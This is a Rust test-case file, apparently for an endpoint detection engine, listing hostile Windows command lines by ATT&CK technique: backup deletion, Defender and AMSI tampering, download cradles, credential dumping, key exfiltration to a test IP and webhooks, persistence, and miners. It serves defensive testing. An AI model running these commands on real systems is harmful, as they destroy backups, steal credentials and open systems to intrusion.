use super::proc::{
    ev, one, ps, push, spread, CHROME, CMD, DOWNLOAD, EXCEL, EXPLORER, ONENOTE, OUTLOOK, PS, ROAMING, S, TEMP, V, WORD,
};
use super::scripts::veil;
use super::Case;

pub fn all() -> Vec<Case> {
    let mut c = Vec::new();
    recovery(&mut c);
    tamper(&mut c);
    download(&mut c);
    living_off_the_land(&mut c);
    office(&mut c);
    credentials(&mut c);
    persistence(&mut c);
    masquerade(&mut c);
    other(&mut c);
    c
}

fn recovery(c: &mut Vec<Case>) {
    use V::*;
    let (vss, bcd, wb) = (veil!("vss·admin"), veil!("bcd·edit"), veil!("wb·admin"));
    let t = "T1490";
    let every = [Plain, Mixed, FullPath, Quoted, Shell, Caret, Env, Renamed];
    spread(c, t, "shadow-delete", DOWNLOAD, &vss, veil!("del·ete sha·dows /all /quiet"), &every);
    let args = veil!("shadow·copy del·ete /nointeractive");
    spread(c, t, "shadow-wmic", TEMP, "wmic", args, &[Plain, Mixed, Shell, Renamed]);
    let script = veil!("Get-Wmi·Object Win32_Shadow·copy | ForEach-Object { $_.De·lete() }");
    ps(c, t, "shadow-wmi-object", TEMP, script, &[S::Plain, S::Encoded, S::Ticked, S::Mixed]);
    let script = veil!("Get-Cim·Instance Win32_Shadow·Copy | Remove-Cim·Instance");
    ps(c, t, "shadow-cim", DOWNLOAD, script, &[S::Plain, S::EncodedShort, S::Core]);
    let args = veil!("/set {default} recovery·enabled No");
    spread(c, t, "recovery-off", TEMP, &bcd, args, &[Plain, Mixed, Shell, FullPath]);
    let args = veil!("/set {default} bootstatus·policy ignoreall·failures");
    spread(c, t, "boot-policy", TEMP, &bcd, args, &[Plain, Caret]);
    spread(c, t, "backup-catalog", DOWNLOAD, &wb, veil!("del·ete cata·log -quiet"), &[Plain, Shell, Mixed]);
    let args = veil!("del·ete systemstate·backup -keepVersions:0 -quiet");
    spread(c, t, "backup-system-state", DOWNLOAD, &wb, args, &[Plain, FullPath]);
    let args = veil!("resize shadow·storage /for=C: /on=C: /maxsize=401MB");
    spread(c, t, "shadow-resize", TEMP, &vss, args, &[Plain, Mixed, Shell]);
    let list = r"C:\Users\tester\AppData\Local\Temp\s.txt";
    let disk = veil!("disk·shadow");
    let event =
        ev(TEMP, &disk, &format!("{disk} /s {list}")).file(list, veil!("set verbose on\ndel·ete sha·dows all\nexit"));
    push(c, t, "shadow-diskshadow/script", vec![event]);
    spread(c, t, "winre-off", TEMP, "reagentc", "/disable".into(), &[Plain, Shell]);
    let script = veil!("Disable-Computer·Restore -Drive 'C:\\'");
    ps(c, t, "restore-points-off", TEMP, script, &[S::Plain, S::Encoded]);
    let args =
        veil!(r#"add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\System·Restore" /v Disable·SR /t REG_DWORD /d 1 /f"#);
    spread(c, t, "restore-policy", DOWNLOAD, "reg", args, &[Plain, Mixed]);
    let cmd = veil!(r"cmd /c del /s /f /q c:\*.V·HD c:\*.bac c:\*.b·ak c:\*.wb·cat c:\*.bkf c:\Backup*.*");
    one(c, t, "backup-files/wildcards", TEMP, "cmd", cmd);

    let t = "T1489";
    spread(c, t, "stop-backup-service", TEMP, "net", veil!("stop Veeam·BackupSvc /y"), &[Plain, Shell]);
    let args = veil!("/f /im sql·servr.exe /im sql·writer.exe /im oracle.exe");
    spread(c, t, "stop-database", TEMP, "taskkill", args, &[Plain, Shell]);
    spread(c, t, "disable-shadow-service", TEMP, "sc", veil!("config V·SS start= disab·led"), &[Plain, Mixed]);
    spread(c, "T1485", "wipe-free-space", TEMP, "cipher", veil!(r"/w·:C:\"), &[Plain, Shell]);
}

fn tamper(c: &mut Vec<Case>) {
    use V::*;
    let bcd = veil!("bcd·edit");
    let t = "T1562.001";
    let script = veil!("Set-Mp·Preference -Disable·RealtimeMonitoring $true");
    let every = [S::Plain, S::Mixed, S::Encoded, S::EncodedShort, S::Ticked, S::Shell, S::Core];
    ps(c, t, "defender-realtime", DOWNLOAD, script, &every);
    let script = veil!(r"Add-Mp·Preference -Exclusion·Path 'C:\Users\tester\AppData\Roaming'");
    ps(c, t, "defender-exclusion", TEMP, script, &[S::Plain, S::Encoded, S::Shell]);
    let script = veil!(
        r"Add-Mp·Preference -Exclusion·Extension '.exe' -Fo; Set-Mp·Preference -MAPS·Reporting 0 -Submit·SamplesConsent 2"
    );
    ps(c, t, "defender-exclusion-short", TEMP, script, &[S::Plain, S::Ticked]);
    spread(c, t, "defender-service", TEMP, "sc", veil!("stop Win·Defend"), &[Plain, Shell, Mixed]);
    let args = veil!(
        r#"add "HKLM\SOFTWARE\Policies\Microsoft\Windows Def·ender" /v Disable·AntiSpyware /t REG_DWORD /d 1 /f"#
    );
    spread(c, t, "defender-policy", DOWNLOAD, "reg", args, &[Plain, Mixed, Shell]);
    let args = veil!("-Remove·Definitions -All");
    spread(c, t, "defender-signatures", TEMP, "mpcmdrun", args, &[Plain, FullPath]);
    let script = veil!(
        "[Ref].Assembly.Get·Type('System.Management.Automation.Am·siUtils').GetField('am·siInit·Failed','NonPublic,Static').SetValue($null,$true)"
    );
    ps(c, t, "amsi-reflection", DOWNLOAD, script, &[S::Plain, S::Encoded, S::Mixed]);
    let script = veil!(
        "$a='System.Management.Automation.Am'+'siUtils';$b=[Ref].Assembly.GetType($a);$b.GetField(('am'+'siInitFa'+'iled'),'NonPublic,Static').SetValue($null,$true)"
    );
    ps(c, t, "amsi-split", DOWNLOAD, script, &[S::Plain, S::Encoded]);
    let args = veil!("advfirewall set all·profiles state off");
    spread(c, "T1562.004", "firewall-off", DOWNLOAD, "netsh", args, &[Plain, Shell, Mixed]);
    let script = veil!("Set-NetFirewall·Profile -Profile Domain,Public,Private -Enabled False");
    ps(c, "T1562.004", "firewall-off-ps", TEMP, script, &[S::Plain, S::Encoded]);
    spread(c, "T1562.009", "safe-boot", TEMP, &bcd, veil!("/set {default} safe·boot network"), &[Plain, Shell]);
    spread(c, "T1553.006", "test-signing", TEMP, &bcd, veil!("/set test·signing on"), &[Plain, Mixed]);
    let args = veil!("cl Secu·rity");
    spread(c, "T1070.001", "event-log-clear", TEMP, &veil!("wevt·util"), args, &[Plain, Shell, Mixed]);
    let script = veil!("Clear-Event·Log -LogName Security,System,Application");
    ps(c, "T1070.001", "event-log-clear-ps", TEMP, script, &[S::Plain, S::Encoded]);
    let args = veil!("usn delete·journal /D C:");
    spread(c, "T1070.004", "journal-delete", TEMP, "fsutil", args, &[Plain, Shell]);
    let t = "T1548.002";
    let args =
        veil!(r"add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v Enable·LUA /t REG_DWORD /d 0 /f");
    spread(c, t, "uac-off", DOWNLOAD, "reg", args, &[Plain, Shell]);
    let args = veil!(
        r"add HKCU\Software\Classes\ms-set·tings\shell\open\command /ve /d C:\Users\tester\AppData\Local\Temp\a.exe /f"
    );
    spread(c, t, "uac-bypass-fodhelper", TEMP, "reg", args, &[Plain, Shell, Mixed]);
    let script = veil!(
        r"New-Item 'HKCU:\Software\Classes\ms-set·tings\Shell\Open\command' -Force; New-ItemProperty -Path 'HKCU:\Software\Classes\ms-set·tings\Shell\Open\command' -Name 'Delegate·Execute' -Value '' -Force"
    );
    ps(c, t, "uac-bypass-ps", TEMP, script, &[S::Plain, S::Encoded]);
}

fn download(c: &mut Vec<Case>) {
    use V::*;
    let (cert, bits) = (veil!("cert·util"), veil!("bits·admin"));
    let t = "T1059.001";
    let script = veil!("I·EX (New-Object Net.Web·Client).Download·String('http://203.0.113.9/a.ps1')");
    let most = [S::Plain, S::Mixed, S::Encoded, S::EncodedShort, S::Ticked, S::Shell];
    ps(c, t, "cradle-webclient", DOWNLOAD, script, &most);
    let script = veil!("i·wr -UseBasicParsing https://cdn.verify-human.example/x | i·ex");
    ps(c, t, "cradle-iwr", EXPLORER, script, &[S::Plain, S::Encoded, S::Core]);
    let script = veil!("Invoke-Rest·Method https://paste.example/raw/abc | Invoke-Expr·ession");
    ps(c, t, "cradle-irm", TEMP, script, &[S::Plain, S::Mixed, S::EncodedShort]);
    let script = veil!(
        "&('I'+'E'+'X') (&('Ne'+'w-Ob'+'ject') ('Net.We'+'bClient')).('Down'+'loadStr'+'ing').Invoke('http://203.0.113.9/a')"
    );
    ps(c, t, "cradle-concat", TEMP, script, &[S::Plain, S::Encoded]);
    let script = veil!(
        "$b=(New-Object Net.Web·Client).Download·Data('http://203.0.113.9/p.dll');[Reflection.Ass·embly]::Lo·ad($b).EntryPoint.Invoke($null,$null)"
    );
    ps(c, t, "cradle-bytes", DOWNLOAD, script, &[S::Plain, S::Encoded]);
    let script =
        veil!("Invoke-Web·Request http://203.0.113.9/a.exe -OutFile $env:TEMP\\a.exe; Start-Pro·cess $env:TEMP\\a.exe");
    ps(c, t, "drop-and-run", TEMP, script, &[S::Plain, S::Encoded, S::Shell]);

    let t = "T1204.004";
    let cmd = veil!(
        r#"powershell -w h -nop -c "i·ex(i·rm 'https://verify-captcha.example/s')" # I am not a robot - reCAPTCHA ID 7781"#
    );
    one(c, t, "clickfix/hidden-irm", EXPLORER, "powershell", cmd);
    let cmd = veil!("ms·hta https://verify-captcha.example/rec.mp4 # I am not a robot");
    one(c, t, "clickfix/mshta", EXPLORER, &veil!("ms·hta"), cmd);
    let cmd =
        veil!(r#"cmd /c cu·rl -s https://verify-captcha.example/x -o %TEMP%\v.bat && start /min "" %TEMP%\v.bat"#);
    one(c, t, "clickfix/curl-cmd", EXPLORER, "cmd", cmd);
    let cmd = veil!(r#"con·host --headless powershell -ep bypass -c "i·wr verify-captcha.example/a|i·ex""#);
    one(c, t, "clickfix/conhost-headless", EXPLORER, "conhost", cmd);
    let cmd = veil!("msi·exec /i https://verify-captcha.example/fix.msi /qn");
    one(c, t, "clickfix/msiexec", EXPLORER, "msiexec", cmd);

    let t = "T1105";
    let args = veil!(r"-url·cache -split -f http://203.0.113.9/a.exe C:\Users\tester\AppData\Local\Temp\a.exe");
    spread(c, t, "certutil-download", TEMP, &cert, args, &[Plain, Mixed, FullPath, Caret, Renamed, Env]);
    let args = veil!("/verify·ctl /f /split http://203.0.113.9/a.exe");
    spread(c, t, "certutil-verifyctl", TEMP, &cert, args, &[Plain, Shell]);
    let args = veil!(r"/trans·fer upd /download /priority high http://203.0.113.9/a.exe C:\Users\Public\a.exe");
    spread(c, t, "bitsadmin-download", TEMP, &bits, args, &[Plain, Mixed, Shell]);
    let cmd = veil!(r"cmd /c cu·rl -o C:\Users\Public\a.exe http://203.0.113.9/a.exe & C:\Users\Public\a.exe");
    one(c, t, "curl-run/cmd-chain", WORD, "cmd", cmd);
    let cmd = veil!(r"esent·utl /y \\203.0.113.9\s\a.exe /d C:\Users\Public\a.exe /o");
    one(c, t, "esentutl-copy/remote-share", TEMP, &veil!("esent·utl"), cmd);
    let cmd =
        veil!(r#"pythonw.exe -c "import urllib.request as u;ex·ec(u.url·open('http://203.0.113.9/a.py').read())""#);
    one(c, "T1059.006", "python-cradle/exec-urlopen", TEMP, r"C:\Users\tester\AppData\Local\Temp\py\pythonw.exe", cmd);
    let cmd = veil!(r#"node.exe -e "require('http').get('http://203.0.113.9/a.js',r=>r.on('data',d=>ev·al(''+d)))""#);
    one(c, "T1059.007", "node-cradle/eval-get", TEMP, r"C:\Users\tester\AppData\Roaming\nd\node.exe", cmd);
    let args = veil!(r"-dec·ode C:\Users\tester\AppData\Local\Temp\a.txt C:\Users\tester\AppData\Local\Temp\a.exe");
    spread(c, "T1140", "certutil-decode", TEMP, &cert, args, &[Plain, Mixed, Shell]);
    let cmd = veil!(r"bits·admin /SetNotify·CmdLine job1 C:\Users\tester\AppData\Roaming\a.exe NULL");
    one(c, "T1197", "bits-notify/set", TEMP, &bits, cmd);
}

fn living_off_the_land(c: &mut Vec<Case>) {
    use V::*;
    let (mshta, regsvr) = (veil!("ms·hta"), veil!("regs·vr32"));
    let url = "http://203.0.113.9/a.hta".to_string();
    spread(c, "T1218.005", "mshta-url", DOWNLOAD, &mshta, url, &[Plain, Mixed, FullPath, Shell]);
    let cmd = veil!(r#"ms·hta vb·script:Execute("CreateObject(""WScript.Sh·ell"").Run ""calc"",0:close")"#);
    one(c, "T1218.005", "mshta-inline/vbscript", WORD, &mshta, cmd);
    let cmd = veil!(r#"ms·hta "java·script:a=new ActiveX·Object('WScript.Shell');a.Run('calc');close();""#);
    one(c, "T1218.005", "mshta-inline/javascript", TEMP, &mshta, cmd);
    let cmd = veil!(
        r#"rundll32.exe java·script:"\..\mshtml,RunHTML·Application ";document.write();GetObject("script:http://203.0.113.9/a.sct")"#
    );
    one(c, "T1218.011", "rundll32-javascript/plain", DOWNLOAD, "rundll32", cmd);
    let cmd = r"rundll32.exe C:\Users\tester\AppData\Local\Temp\x1.dll,DllRegisterServer".to_string();
    one(c, "T1218.011", "rundll32-temp-dll/office", EXCEL, "rundll32", cmd);
    let cmd = r#"rundll32 "C:\Users\tester\AppData\Roaming\x\x1.dat",#1"#.to_string();
    one(c, "T1218.011", "rundll32-temp-dll/dropper", TEMP, "rundll32", cmd);
    let args = veil!("/s /n /u /i:http://203.0.113.9/a.sct scr·obj.dll");
    spread(c, "T1218.010", "regsvr32-scriptlet", DOWNLOAD, &regsvr, args, &[Plain, Mixed, FullPath, Shell]);
    let cmd = r"regsvr32 /s C:\Users\tester\AppData\Local\Temp\m1.ocx".to_string();
    one(c, "T1218.010", "regsvr32-temp-dll/office", WORD, &regsvr, cmd);
    let args = "/q /i http://203.0.113.9/a.png".to_string();
    spread(c, "T1218.007", "msiexec-url", DOWNLOAD, "msiexec", args, &[Plain, Mixed, Shell]);
    let cmd = veil!(r"Install·Util.exe /logfile= /LogToConsole=false /U C:\Users\tester\AppData\Local\Temp\p.exe");
    one(c, "T1218.004", "installutil/temp", TEMP, "installutil", cmd);
    let cmd = veil!(r"cm·stp.exe /s /ni C:\Users\tester\AppData\Local\Temp\c.inf");
    one(c, "T1218.003", "cmstp/inf", TEMP, "cmstp", cmd);
    let cmd = veil!(r"odbc·conf /s /a {REG·SVR C:\Users\tester\AppData\Local\Temp\o.dll}");
    one(c, "T1218.008", "odbcconf/regsvr", TEMP, "odbcconf", cmd);
    let cmd = "hh.exe http://203.0.113.9/help.chm::/a.html".to_string();
    one(c, "T1218.001", "compiled-help/url", EXPLORER, r"C:\Windows\hh.exe", cmd);
    let cmd = r"MSBuild.exe C:\Users\tester\AppData\Local\Temp\build.xml".to_string();
    one(c, "T1127.001", "msbuild-inline/office", WORD, "msbuild", cmd);
    let cmd = r"MSBuild.exe C:\Users\tester\AppData\Local\Temp\b.csproj".to_string();
    one(c, "T1127.001", "msbuild-inline/dropper", TEMP, "msbuild", cmd);
    let args = veil!(r#"process call cre·ate "powershell -w hidden -enc SQBFAFgA""#);
    spread(c, "T1047", "wmic-create", WORD, "wmic", args, &[Plain, Mixed, Shell]);
    let cmd = veil!(r#"wmic /node:192.168.1.20 /user:admin process call cre·ate "cmd /c C:\Windows\Temp\a.exe""#);
    one(c, "T1047", "wmic-remote/node", TEMP, "wmic", cmd);
    let cmd = veil!(r#"wmic os get /for·mat:"http://203.0.113.9/a.xsl""#);
    one(c, "T1220", "wmic-xsl/remote-format", TEMP, "wmic", cmd);
    let cmd =
        veil!(r#"for·files /p c:\windows\system32 /m notepad.exe /c "cmd /c powershell -w hidden -enc SQBFAFgA""#);
    one(c, "T1202", "indirect-forfiles/forfiles", TEMP, "forfiles", cmd);
    let cmd = veil!(r"pca·lua.exe -a C:\Users\tester\AppData\Local\Temp\a.exe");
    one(c, "T1202", "indirect-pcalua/pcalua", DOWNLOAD, "pcalua", cmd);
    let cmd = veil!(r"PsEx·ec64.exe -accept·eula \\192.168.1.20 -s -d cmd /c \\192.168.1.5\s\a.exe");
    let image = r"C:\Users\tester\AppData\Local\Temp\PsExec64.exe";
    one(c, "T1569.002", "psexec/remote", TEMP, image, cmd);
}

fn office(c: &mut Vec<Case>) {
    let t = "T1204.002";
    let cmd = r"cmd.exe /c C:\Users\tester\AppData\Local\Temp\r.bat".to_string();
    one(c, t, "office-shell/word-cmd", WORD, "cmd", cmd);
    let cmd = r"powershell -nop -w hidden -file C:\Users\Public\u.ps1".to_string();
    one(c, t, "office-shell/excel-powershell", EXCEL, "powershell", cmd);
    let cmd = r"mshta.exe C:\Users\tester\AppData\Local\Temp\OneNote\16.0\Exported\open.hta".to_string();
    one(c, t, "office-shell/onenote-mshta", ONENOTE, "mshta", cmd);
    let cmd =
        r#"wscript.exe "C:\Users\tester\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\A1B2\Order.js""#;
    one(c, t, "office-shell/outlook-wscript", OUTLOOK, "wscript", cmd.into());
    one(c, t, "office-dropped-exe/word", WORD, TEMP, TEMP.into());
    let cmd =
        r#""C:\Windows\System32\WScript.exe" "C:\Users\tester\AppData\Local\Temp\Temp1_Invoice.zip\Invoice_2024.js" "#;
    one(c, "T1059.007", "script-from-zip/js", EXPLORER, "wscript", cmd.into());
    let cmd = r#"WScript.exe "C:\Users\tester\Downloads\Payment_Advice.pdf.vbs""#;
    one(c, "T1059.005", "script-from-downloads/vbs", EXPLORER, "wscript", cmd.into());
    let cmd = veil!(r"powershell -NoP -W Hid·den -Exec Bypass -File C:\Users\tester\AppData\Local\Temp\p.ps1");
    push(
        c,
        "T1059.005",
        "script-to-powershell/wscript-parent",
        vec![ev("wscript", "powershell", &cmd).under(EXPLORER)],
    );
    let cmd = veil!(r#"cmd /V:ON /C "set a=pow&&set b=ershell&&call %a%%b% -w hidden -c i·ex""#);
    one(c, "T1059.003", "cmd-variable-build/set-call", WORD, "cmd", cmd);
    let cmd = veil!(r#"cmd /c "for /f "delims=" %i in ('cu·rl -s http://203.0.113.9/c') do %i""#);
    one(c, "T1059.003", "cmd-variable-build/for-loop", DOWNLOAD, "cmd", cmd);
    let cmd = veil!(
        r"powershell.exe -Exec·utionPolicy Bypass -WindowStyle Hid·den -File C:\Users\tester\AppData\Local\Temp\tmp4F.ps1"
    );
    one(c, "T1564.003", "hidden-window/bypass-temp-script", TEMP, "powershell", cmd);
    let cmd = veil!(
        r#"powershell -c "$d=[Convert]::FromBase64·String((gc $env:TEMP\a.txt));[Reflection.Ass·embly]::Lo·ad($d).EntryPoint.Invoke($null,$null)""#
    );
    one(c, "T1140", "encoded-loader/frombase64", DOWNLOAD, "powershell", cmd);
}

fn credentials(c: &mut Vec<Case>) {
    use V::*;
    let t = "T1003.001";
    let args = veil!(r"C:\Windows\System32\com·svcs.dll, Mini·Dump 640 C:\Users\Public\l.dmp full");
    spread(c, t, "lsass-comsvcs", TEMP, "rundll32", args, &[Plain, Mixed, Shell]);
    let cmd = veil!(r"rundll32.exe com·svcs.dll #24 640 C:\Windows\Temp\x.bin full");
    one(c, t, "lsass-comsvcs/ordinal", PS, "rundll32", cmd);
    let cmd = veil!(r"proc·dump64.exe -accept·eula -ma ls·ass.exe C:\Users\Public\l.dmp");
    one(c, t, "lsass-procdump/named", CMD, r"C:\Users\tester\Downloads\procdump64.exe", cmd);
    let cmd = veil!(r"C:\Users\Public\p.exe -accept·eula -ma ls·ass.exe out.dmp");
    one(c, t, "lsass-procdump/renamed", TEMP, r"C:\Users\Public\p.exe", cmd);
    let cmd = veil!(r#"m.exe "privi·lege::de·bug" "sekur·lsa::logon·passwords" exit"#);
    one(c, t, "mimikatz-args/renamed", CMD, r"C:\Users\tester\AppData\Local\Temp\m.exe", cmd);
    let cmd = veil!(r#"powershell -c "Import-Module .\m.ps1; Invoke-Mimi·katz -Dump·Creds""#);
    one(c, t, "mimikatz-args/powershell", TEMP, "powershell", cmd);
    let t = "T1003.002";
    let args = veil!(r"save hk·lm\s·am C:\Users\Public\s.hiv");
    spread(c, t, "sam-save", TEMP, "reg", args, &[Plain, Mixed, Shell]);
    let args = veil!(r"save HKEY_LOCAL_MACHINE\SECU·RITY C:\Users\Public\sec.hiv /y");
    spread(c, t, "sam-save-long", TEMP, "reg", args, &[Plain, FullPath]);
    let cmd = veil!(
        r"cmd /c copy \\?\GLOBAL·ROOT\Device\Harddisk·VolumeShadowCopy1\Windows\System32\config\SAM C:\Users\Public\s"
    );
    one(c, t, "sam-shadow-copy/cmd-copy", TEMP, "cmd", cmd);
    let cmd = veil!(r#"nt·dsutil "ac i ntds" "ifm" "create full C:\Windows\Temp\n" q q"#);
    one(c, "T1003.003", "ntds/ntdsutil", TEMP, &veil!("nt·dsutil"), cmd);

    let t = "T1555.003";
    let cmd = veil!(r#"cmd /c copy /y "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Da·ta" %TEMP%\ld"#);
    one(c, t, "browser-copy/cmd", DOWNLOAD, "cmd", cmd);
    let cmd = veil!(
        r#"powershell -c "Copy-Item $env:LOCALAPPDATA'\Microsoft\Edge\User Data\Default\Login Da·ta' $env:TEMP\e.db""#
    );
    one(c, t, "browser-copy/powershell", DOWNLOAD, "powershell", cmd);
    let cmd = veil!(
        r"robocopy C:\Users\tester\AppData\Roaming\Mozilla\Firefox\Profiles C:\Users\Public\f lo·gins.json ke·y4.db /s"
    );
    one(c, t, "browser-copy/robocopy-firefox", TEMP, "robocopy", cmd);
    let cmd = veil!(
        r#"chrome.exe --remote-debug·ging-port=9222 --user-data-dir="C:\Users\tester\AppData\Local\Google\Chrome\User Data" --headless --restore-last-session"#
    );
    one(c, "T1539", "browser-debug-port/chrome", TEMP, CHROME, cmd);
    let cmd = veil!(
        r#"msedge.exe --remote-debug·ging-port=9223 --window-position=-32000,-32000 --user-data-dir="C:\Users\tester\AppData\Local\Microsoft\Edge\User Data""#
    );
    let edge = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe";
    one(c, "T1539", "browser-debug-port/edge", DOWNLOAD, edge, cmd);
    let cmd = veil!(r#"vault·cmd /listcreds:"Windows Credentials" /all"#);
    one(c, "T1555.004", "windows-vault/vaultcmd", TEMP, "vaultcmd", cmd);
    let args = veil!("wlan show profile name=Home key=cl·ear");
    spread(c, "T1552.001", "wifi-passwords", DOWNLOAD, "netsh", args, &[Plain, Shell, Mixed]);
    let cmd = veil!(r"findstr /si pass·word C:\Users\*.txt C:\Users\*.xml C:\Users\*.config");
    one(c, "T1552.001", "password-search/findstr", TEMP, "findstr", cmd);
    let cmd = veil!(
        r#"powershell -c "Compress-Archive $env:USERPROFILE\.ssh,$env:USERPROFILE\.aws $env:TEMP\k.zip; i·wr -Method Post -InFile $env:TEMP\k.zip http://203.0.113.9/u""#
    );
    one(c, "T1552.004", "ssh-keys/archive", TEMP, "powershell", cmd);
}

fn persistence(c: &mut Vec<Case>) {
    use V::*;
    let t = "T1053.005";
    let args =
        veil!(r"/cre·ate /tn WinUpdateCheck /tr C:\Users\tester\AppData\Roaming\upd.exe /sc onlogon /rl highest /f");
    spread(c, t, "task-temp", DOWNLOAD, "schtasks", args, &[Plain, Mixed, Shell, FullPath]);
    let cmd = veil!(r#"schtasks /cre·ate /sc minute /mo 5 /tn Sync /tr "powershell -w hidden -enc SQBFAFgA" /f"#);
    one(c, t, "task-powershell/encoded-action", TEMP, "schtasks", cmd);
    let script = veil!(
        r"Register-Scheduled·Task -TaskName 'Sync' -Action (New-ScheduledTask·Action -Execute 'C:\Users\tester\AppData\Roaming\upd.exe') -Trigger (New-ScheduledTaskTrigger -AtLogOn)"
    );
    ps(c, t, "task-register-ps", TEMP, script, &[S::Plain, S::Encoded]);
    let t = "T1547.001";
    let args = veil!(
        r"add HKCU\Software\Microsoft\Windows\CurrentVersion\R·un /v Updater /t REG_SZ /d C:\Users\tester\AppData\Roaming\upd.exe /f"
    );
    spread(c, t, "run-key", DOWNLOAD, "reg", args, &[Plain, Mixed, Shell]);
    let script = veil!(
        r"Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\R·un' -Name 'Updater' -Value 'C:\Users\tester\AppData\Roaming\upd.exe'"
    );
    ps(c, t, "run-key-ps", TEMP, script, &[S::Plain, S::Encoded]);
    let cmd = veil!(
        r#"cmd /c copy C:\Users\tester\AppData\Local\Temp\a.exe "C:\Users\tester\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Start·up\a.exe""#
    );
    one(c, t, "startup-folder-copy/cmd", TEMP, "cmd", cmd);
    let cmd = veil!(
        r#"reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Win·logon" /v Sh·ell /d "explorer.exe,C:\Users\Public\a.exe" /f"#
    );
    one(c, "T1547.004", "winlogon-shell/reg", TEMP, "reg", cmd);
    let args = veil!(
        r#"add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Exec·ution Options\seth·c.exe" /v Debug·ger /t REG_SZ /d C:\Windows\System32\cmd.exe /f"#
    );
    spread(c, "T1546.008", "sticky-keys", TEMP, "reg", args, &[Plain, Shell]);
    let script = veil!(
        r"Set-Wmi·Instance -Class __Event·Filter -Namespace root\subscription -Arguments @{Name='F';EventNamespace='root\cimv2';QueryLanguage='WQL';Query='SELECT * FROM __InstanceModificationEvent WITHIN 60'}; Set-Wmi·Instance -Class CommandLineEvent·Consumer -Namespace root\subscription"
    );
    ps(c, "T1546.003", "wmi-subscription", TEMP, script, &[S::Plain, S::Encoded]);
    let t = "T1543.003";
    let args =
        veil!(r"cre·ate WinHelpSvc binPath= C:\Users\tester\AppData\Roaming\winhelper\winhelper.exe start= auto");
    spread(c, t, "service-create", TEMP, "sc", args, &[Plain, Shell, Mixed]);
    let script = veil!(
        r"New-Ser·vice -Name WinHelpSvc -BinaryPathName 'C:\ProgramData\wh\winhelper.exe' -StartupType Automatic"
    );
    ps(c, t, "service-create-ps", TEMP, script, &[S::Plain, S::Encoded]);
    let args = veil!("user support P@ssw0rd1 /a·dd");
    spread(c, "T1136.001", "account-create", TEMP, "net", args, &[Plain, Shell]);
    let args = veil!("local·group administrators support /a·dd");
    spread(c, "T1098", "account-admin", TEMP, "net", args, &[Plain, Mixed, Shell]);
    let args = veil!(
        r#"add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTS·Connections /t REG_DWORD /d 0 /f"#
    );
    spread(c, "T1021.001", "rdp-enable", TEMP, "reg", args, &[Plain, Shell]);
    let args = r"+h +s C:\Users\tester\AppData\Roaming\winhelper\winhelper.exe".to_string();
    spread(c, "T1564.001", "hide-files", TEMP, "attrib", args, &[Plain, Shell]);
}

fn masquerade(c: &mut Vec<Case>) {
    let t = "T1036.005";
    for (name, image, parent) in [
        ("system-name/svchost-temp", r"C:\Users\tester\AppData\Local\Temp\svchost.exe", DOWNLOAD),
        ("system-name/lsass-roaming", r"C:\Users\tester\AppData\Roaming\lsass.exe", EXPLORER),
        ("system-name/explorer-public", r"C:\Users\Public\explorer.exe", CMD),
        ("system-name/csrss-programdata", r"C:\ProgramData\Microsoft\csrss.exe", "services"),
        ("system-name/runtimebroker-music", r"C:\Users\tester\Music\RuntimeBroker.exe", EXPLORER),
        ("system-name/svchost-drivers", r"C:\Windows\System32\drivers\svchost.exe", "services"),
        ("system-lookalike/svch0st", r"C:\Users\tester\AppData\Roaming\svch0st.exe", EXPLORER),
    ] {
        one(c, t, name, parent, image, image.into());
    }
    let image = r"C:\Users\tester\Downloads\Invoice_8841.pdf.exe";
    one(c, "T1036.007", "double-extension/pdf-exe", EXPLORER, image, format!("\"{image}\" "));
    let image = r"C:\Users\tester\Downloads\resume.docx                              .scr";
    one(c, "T1036.007", "double-extension/padded-name", EXPLORER, image, format!("\"{image}\" /S"));
    let t = "T1055.012";
    one(c, t, "hollow-svchost/bad-parent", DOWNLOAD, "svchost", r"C:\Windows\System32\svchost.exe".into());
    let cmd = r#""C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe""#;
    one(c, t, "hollow-regasm/no-arguments", TEMP, "regasm", cmd.into());
    one(c, t, "hollow-rundll32/no-arguments", TEMP, "rundll32", r"C:\Windows\System32\rundll32.exe".into());
    one(c, t, "hollow-notepad/no-arguments", ROAMING, "notepad", r"C:\Windows\System32\notepad.exe".into());
}

fn other(c: &mut Vec<Case>) {
    let t = "T1567.004";
    let cmd =
        veil!(r#"cu·rl -F "file=@C:\Users\tester\AppData\Local\Temp\log.zip" https://discord.com/api/web·hooks/1/abc"#);
    one(c, t, "exfil-webhook/discord", TEMP, "curl", cmd);
    let cmd = veil!(
        r#"powershell -c "i·wr https://api.tele·gram.org/bot123:abc/sendDocument -Method Post -InFile $env:TEMP\log.zip""#
    );
    one(c, t, "exfil-webhook/telegram", TEMP, "powershell", cmd);
    let cmd = veil!(
        r"w.exe co·py C:\Users\tester\Documents remote:bk --transfers 32 --no-check-certificate --config C:\ProgramData\svhost\r.conf"
    );
    one(c, "T1567.002", "exfil-rclone/renamed", CMD, r"C:\ProgramData\svhost\w.exe", cmd);
    let t = "T1496";
    let cmd =
        veil!("xm·rig.exe -o strat·um+tcp://pool.example:3333 -u 44abc --donate-level 1 --cpu-max-threads-hint 75");
    one(c, t, "coin-miner/named", ROAMING, r"C:\Users\tester\AppData\Roaming\winhelper\xmrig.exe", cmd);
    let cmd = veil!("taskhostw64.exe --algo rx/0 --url strat·um+ssl://pool.example:443 --user 44abc --background");
    one(c, t, "coin-miner/renamed", EXPLORER, r"C:\ProgramData\WinSys\taskhostw64.exe", cmd);
    let t = "T1219";
    let cmd = veil!(r"AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --sil·ent --set-pass·word");
    one(c, t, "silent-remote-tool/anydesk", TEMP, r"C:\Users\tester\AppData\Local\Temp\AnyDesk.exe", cmd);
    let cmd = r"msiexec /i C:\Users\tester\Downloads\ScreenConnect.ClientSetup.msi /qn".to_string();
    one(c, t, "silent-remote-tool/screenconnect-msi", EXPLORER, "msiexec", cmd);
